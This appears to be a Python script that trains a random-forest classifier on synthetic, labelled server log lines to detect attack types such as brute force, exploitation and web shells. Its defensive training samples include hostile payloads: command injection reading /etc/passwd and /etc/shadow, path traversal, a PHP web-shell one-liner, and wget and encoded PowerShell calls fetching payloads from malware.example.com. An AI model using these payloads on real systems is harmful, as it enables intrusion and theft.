import os
import sys
import joblib
import pandas as pd
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble import RandomForestClassifier
from sklearn.model_selection import train_test_split, cross_val_score
from sklearn.metrics import classification_report, confusion_matrix

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

SYNTHETIC_DATA = [
    # brute_force (20)
    ("Failed password for root from 192.168.1.100 port 22 ssh2", "brute_force"),
    ("Failed password for admin from 10.0.0.50 port 22 ssh2", "brute_force"),
    ("Failed password for ubuntu from 192.168.1.200 port 22 ssh2", "brute_force"),
    ("Failed password for test from 172.16.0.99 port 22 ssh2", "brute_force"),
    ("Failed password for oracle from 192.168.1.100 port 22 ssh2", "brute_force"),
    ("Failed password for invalid user admin from 203.0.113.5 port 22 ssh2", "brute_force"),
    ("Failed password for invalid user root from 198.51.100.22 port 22 ssh2", "brute_force"),
    ("Failed password for www-data from 45.33.32.156 port 2222 ssh2", "brute_force"),
    ("Failed password for postgres from 91.121.87.34 port 22 ssh2", "brute_force"),
    ("Failed password for mysql from 185.220.101.1 port 22 ssh2", "brute_force"),
    ("Failed password for administrator from 62.210.124.15 port 22 ssh2", "brute_force"),
    ("Failed password for guest from 51.75.145.200 port 22 ssh2", "brute_force"),
    ("Failed password for user from 167.99.0.11 port 22 ssh2", "brute_force"),
    ("sudo: pam_unix(sudo:auth): authentication failure; logname=root uid=0 euid=0 tty=/dev/pts/0", "brute_force"),
    ("sudo: pam_unix(sudo:auth): authentication failure; logname=admin uid=1001 euid=0 tty=/dev/pts/1", "brute_force"),
    ("sshd[2345]: Failed keyboard-interactive/pam for invalid user admin from 10.10.10.10 port 22 ssh2", "brute_force"),
    ("sshd[2346]: Failed password for bin from 192.168.1.99 port 22 ssh2", "brute_force"),
    ("sshd[2347]: Failed password for daemon from 10.0.0.99 port 22 ssh2", "brute_force"),
    ("sshd[2348]: Failed password for sync from 172.16.0.200 port 22 ssh2", "brute_force"),
    ("sshd[2349]: Failed password for games from 51.75.145.201 port 22 ssh2", "brute_force"),
    # exploitation (20)
    ("GET /?cmd=id HTTP/1.1 200 12", "exploitation"),
    ("GET /?cmd=cat%20/etc/passwd HTTP/1.1 200 1024", "exploitation"),
    ("POST /exec?command=whoami HTTP/1.1 200 6", "exploitation"),
    ("GET /?exec=ls+-la HTTP/1.1 200 256", "exploitation"),
    ("POST /cgi-bin/printenv HTTP/1.1 200 512", "exploitation"),
    ("GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1 200", "exploitation"),
    ("POST /wp-content/plugins/revslider/temp/update_extract/revslider/temp/update_extract/revslider.php HTTP/1.1 200", "exploitation"),
    ("GET /?page=../../../../etc/passwd HTTP/1.1 200", "exploitation"),
    ("POST /api/upload?file=../../../../tmp/shell.php HTTP/1.1 200", "exploitation"),
    ("GET /cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh HTTP/1.1 200", "exploitation"),
    ("POST /index.php?option=com_jce&task=plugin&plugin=imgmanager&file=uploadimg&dir=../../../../tmp HTTP/1.1 200", "exploitation"),
    ("GET /index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id", "exploitation"),
    ("POST /authentication/spring/jwt/../../../../../../../etc/passwd HTTP/1.1 200", "exploitation"),
    ("GET /?cfrui=/proc/self/environ HTTP/1.1 200", "exploitation"),
    ("POST /api/v1/command HTTP/1.1 200 body:{\"cmd\":\"wget http://malware.example.com/backdoor.sh\"}", "exploitation"),
    ("GET /console/images/..%252f..%252f..%252f..%252f..%252f..%252fetc/passwd HTTP/1.1 200", "exploitation"),
    ("POST /api/debug?cmd=cat+/etc/shadow HTTP/1.1 200", "exploitation"),
    ("GET /?class=System&method=exec&args=whoami HTTP/1.1 200", "exploitation"),
    ("POST /graphql?query=mutation+%7B+execCommand%28cmd%3A%22id%22%29+%7B+output+%7D+%7D HTTP/1.1 200", "exploitation"),
    ("GET /actuator/gateway/routes/new.yaml HTTP/1.1 200", "exploitation"),
    # scanning (20)
    ("GET /wp-admin/admin-ajax.php HTTP/1.1 404 123", "scanning"),
    ("GET /wp-login.php HTTP/1.1 200 456", "scanning"),
    ("POST /xmlrpc.php HTTP/1.1 200 789", "scanning"),
    ("GET /wp-content/plugins/akismet/akismet.php HTTP/1.1 404", "scanning"),
    ("GET /administrator/index.php HTTP/1.1 404", "scanning"),
    ("kernel: [UFW BLOCK] IN=eth0 OUT= MAC=... SRC=203.0.113.5 DST=10.0.0.1", "scanning"),
    ("kernel: [UFW BLOCK] IN=eth0 OUT= MAC=... SRC=198.51.100.22 DST=10.0.0.1", "scanning"),
    ("POST /index.php?option=com_fields&view=fields&layout=modal HTTP/1.1 200", "scanning"),
    ("GET /wp-json/wp/v2/users HTTP/1.1 200", "scanning"),
    ("GET /.env HTTP/1.1 404", "scanning"),
    ("POST /index.php?option=com_acymailing&ctrl=... HTTP/1.1 200", "scanning"),
    ("GET /?rest_route=/wp/v2/users HTTP/1.1 200", "scanning"),
    ("GET /phpmyadmin/ HTTP/1.1 404", "scanning"),
    ("GET /wp-content/plugins/woocommerce/README.txt HTTP/1.1 404", "scanning"),
    ("GET /dbadmin/ HTTP/1.1 404", "scanning"),
    ("GET /owa/ HTTP/1.1 404", "scanning"),
    ("GET /ecp/ HTTP/1.1 404", "scanning"),
    ("GET /Autodiscover/Autodiscover.xml HTTP/1.1 404", "scanning"),
    ("GET /server-status HTTP/1.1 404", "scanning"),
    ("GET /actuator/health HTTP/1.1 200", "scanning"),
    # malware (15)
    ("GET /backdoor.php?cmd=ls HTTP/1.1 200 256", "malware"),
    ("POST /shell.aspx?cmd=powershell+-EncodedCommand+SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vbWFsd2FyZS5leGFtcGxlLmNvbS9wYXlsb2FkLmV4ZScp", "malware"),
    ("GET /c99.php?cmd=cat+/etc/passwd HTTP/1.1 200", "malware"),
    ("POST /up.php HTTP/1.1 200 body:<?php system($_GET['cmd']); ?>", "malware"),
    ("GET /wp-content/plugins/akismet/akismet.php?process=../../../../../../tmp/shell.php HTTP/1.1 200", "malware"),
    ("GET /b374k.php?cmd=id HTTP/1.1 200", "malware"),
    ("POST /wp-admin/admin-ajax.php?action=wp_mail_plugin&cmd=id HTTP/1.1 200", "malware"),
    ("DNS query for malware-c2.example.com from 10.0.0.5", "malware"),
    ("DNS query for evil-panel.xyz from 10.0.0.50", "malware"),
    ("Connection to 185.220.101.45:4444 established from internal host", "malware"),
    ("Outbound connection to known C2 server 51.75.145.202:8443 detected", "malware"),
    ("File /tmp/exploit.sh uploaded via web shell activity", "malware"),
    ("Cron job modified by unknown process: /usr/sbin/atd", "malware"),
    ("Suspicious process execution: /tmp/.../x86_64 from non-standard location", "malware"),
    ("ALERT: known malware hash detected in file upload: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", "malware"),
    # dos_ddos (10)
    ("GET / HTTP/1.1 200 1234 from 1000 unique IPs in 60 seconds", "dos_ddos"),
    ("kernel: [UFW BLOCK] IN=eth0 OUT= MAC=... SRC=10.0.0.0/8 DST=10.0.0.1 PROTO=TCP DPT=80", "dos_ddos"),
    ("nginx[1234]: 503 Service Unavailable - too many connections from 10.0.0.0/8", "dos_ddos"),
    ("haproxy[5678]: maxconn reached for backend web_servers - 5000 active connections", "dos_ddos"),
    ("kernel: possible SYN flooding on port 80. Sending cookies.", "dos_ddos"),
    ("nginx[1234]: 499 Client closed connection - 1500 occurrences in 30 seconds", "dos_ddos"),
    ("Connection rate from 45.33.0.0/16 exceeds threshold: 10000 conn/s", "dos_ddos"),
    ("Resource exhaustion: TCP connection table full with 65535 entries", "dos_ddos"),
    ("Cloudflare DDoS alert: HTTP flood targeting /api/ endpoint at 500k rps", "dos_ddos"),
    ("Firewall: 100k packets/second from 51.75.0.0/16 dropped on port 443", "dos_ddos"),
    # normal (20)
    ("Accepted publickey for ubuntu from 10.0.0.5 port 54321 ssh2: psk", "normal"),
    ("Accepted password for john from 10.0.0.10 port 44321 ssh2", "normal"),
    ("Accepted publickey for ubuntu from 10.0.0.5 port 54321 ssh2", "normal"),
    ("session opened for user ubuntu by (uid=0)", "normal"),
    ("session closed for user ubuntu", "normal"),
    ("GET /index.php?option=com_content&view=article&id=1 HTTP/1.1 200 5000", "normal"),
    ("POST /index.php?option=com_users&task=user.login HTTP/1.1 302 0", "normal"),
    ("User logged in from 10.0.0.5 at 08:30:00", "normal"),
    ("User logged out from 10.0.0.5 at 17:00:00", "normal"),
    ("CRON[12345]: pam_unix(cron:session): session opened for user root by (uid=0)", "normal"),
    ("Accepted password for admin from 192.168.1.1 port 22 ssh2", "normal"),
    ("GET / HTTP/1.1 200 1234", "normal"),
    ("POST /api/v1/login HTTP/1.1 401 45", "normal"),
    ("POST /api/v1/login HTTP/1.1 200 89", "normal"),
    ("GET /css/styles.css HTTP/1.1 304 0", "normal"),
    ("GET /js/app.js HTTP/1.1 200 50000", "normal"),
    ("GET /favicon.ico HTTP/1.1 200 1150", "normal"),
    ("POST /api/v1/users HTTP/1.1 201 89", "normal"),
    ("GET /api/v1/health HTTP/1.1 200 16", "normal"),
    ("User changed password successfully for account john.doe", "normal"),
    # reconnaissance (10)
    ("DNS zone transfer request from 45.33.32.156 for example.com", "reconnaissance"),
    ("NMAP scan detected from 198.51.100.22: ports 22,80,443,3306,8080", "reconnaissance"),
    ("sshd[9999]: Bad protocol version identification '\\n' from 45.33.32.156 port 12345", "reconnaissance"),
    ("Unrecognized SSH client from 62.210.124.15: libssh2/1.9.0", "reconnaissance"),
    ("HTTP request with suspicious user-agent: sqlmap/1.7.2stable from 51.75.145.200", "reconnaissance"),
    ("HTTP request with suspicious user-agent: nikto/2.5.0 from 185.220.101.1", "reconnaissance"),
    ("Multiple subdomain enumeration attempts for example.com from 91.121.87.34", "reconnaissance"),
    ("SSL certificate scan detected from 167.99.0.11 on port 443", "reconnaissance"),
    ("Directory brute-forcing detected: 500 requests in 10 seconds to /admin/ paths", "reconnaissance"),
    ("RDP connection attempts from external IP 203.0.113.5 on port 3389", "reconnaissance"),
    # suspicious (10)
    ("sshd[1234]: error: Could not load host key: /etc/ssh/ssh_host_rsa_key", "suspicious"),
    ("sshd[1235]: fatal: Cannot bind any address: Address already in use", "suspicious"),
    ("apache[2345]: PHP Fatal error:  Uncaught Error: Call to undefined function", "suspicious"),
    ("sshd[9999]: Bad protocol version identification from 45.33.32.156 port 12345", "suspicious"),
    ("sudo: pam_unix(sudo:auth): authentication failure; logname=uid=0 euid=0 tty=/dev/pts/0", "suspicious"),
    ("Unexpected reboot: system rebooted without scheduled maintenance window", "suspicious"),
    ("New SSH key added for user root by unknown process", "suspicious"),
    ("User account 'temp_admin' created with UID 0 from unknown IP", "suspicious"),
    ("SUID binary modified: /usr/bin/ping permissions changed to rwsrwsr-x", "suspicious"),
    ("Audit log: SELinux AVC denial for httpd_t trying to execute sh", "suspicious"),
]


def generate_extended_data(n_per_class: int = 100) -> list[tuple[str, str]]:
    import random
    random.seed(42)
    data = SYNTHETIC_DATA.copy()
    classes = {}
    for msg, t in data:
        classes.setdefault(t, []).append(msg)

    base_ips = (
        ["192.168.1." + str(random.randint(1, 255)) for _ in range(20)] +
        ["10.0.0." + str(random.randint(1, 255)) for _ in range(20)] +
        ["172.16.0." + str(random.randint(1, 255)) for _ in range(20)] +
        ["203.0.113." + str(random.randint(1, 255)) for _ in range(20)] +
        ["198.51.100." + str(random.randint(1, 255)) for _ in range(20)] +
        ["45.33.32." + str(random.randint(1, 255)) for _ in range(20)] +
        ["51.75.145." + str(random.randint(1, 255)) for _ in range(20)] +
        ["185.220.101." + str(random.randint(1, 255)) for _ in range(20)]
    )

    for threat_type, msgs in classes.items():
        while len([m for m, t in data if t == threat_type]) < n_per_class:
            base = random.choice(msgs)
            ip = random.choice(base_ips)
            words = base.split()
            for i, w in enumerate(words):
                if w.count(".") == 3 and all(p.isdigit() for p in w.split(".")):
                    words[i] = ip
                    break
            data.append((" ".join(words), threat_type))
    return data


def main():
    print("=" * 60)
    print("AI Cybersecurity Log Analyzer - Model Training")
    print("=" * 60)

    data = generate_extended_data(120)
    df = pd.DataFrame(data, columns=["text", "label"])
    print(f"\nDataset: {len(df)} samples")
    print(f"Classes: {dict(df['label'].value_counts())}")

    X = df["text"]
    y = df["label"]

    X_train, X_test, y_train, y_test = train_test_split(
        X, y, test_size=0.2, random_state=42, stratify=y
    )

    vectorizer = TfidfVectorizer(
        max_features=3000,
        ngram_range=(1, 3),
        analyzer="char_wb",
        sublinear_tf=True,
    )
    X_train_vec = vectorizer.fit_transform(X_train)
    X_test_vec = vectorizer.transform(X_test)

    model = RandomForestClassifier(
        n_estimators=200,
        max_depth=25,
        min_samples_split=3,
        min_samples_leaf=1,
        random_state=42,
        class_weight="balanced_subsample",
        n_jobs=-1,
    )
    model.fit(X_train_vec, y_train)

    cv_scores = cross_val_score(model, X_train_vec, y_train, cv=5)
    print(f"\nCross-validation scores: {cv_scores}")
    print(f"Mean CV accuracy: {cv_scores.mean():.3f} (+/- {cv_scores.std() * 2:.3f})")

    y_pred = model.predict(X_test_vec)
    print("\n" + "=" * 60)
    print("CLASSIFICATION REPORT")
    print("=" * 60)
    print(classification_report(y_test, y_pred))

    print("\nFeature importance (top 20 n-grams):")
    feature_names = vectorizer.get_feature_names_out()
    importances = model.feature_importances_
    top_idx = importances.argsort()[-20:][::-1]
    for i in top_idx:
        print(f"  {feature_names[i]:30s} {importances[i]:.4f}")

    output_dir = os.path.join(os.path.dirname(__file__))
    joblib.dump(model, os.path.join(output_dir, "model.pkl"))
    joblib.dump(vectorizer, os.path.join(output_dir, "vectorizer.pkl"))

    print(f"\n{'=' * 60}")
    print(f"Model saved to {output_dir}/")
    print(f"Training complete! Ready for inference.")
    print(f"{'=' * 60}")


if __name__ == "__main__":
    main()
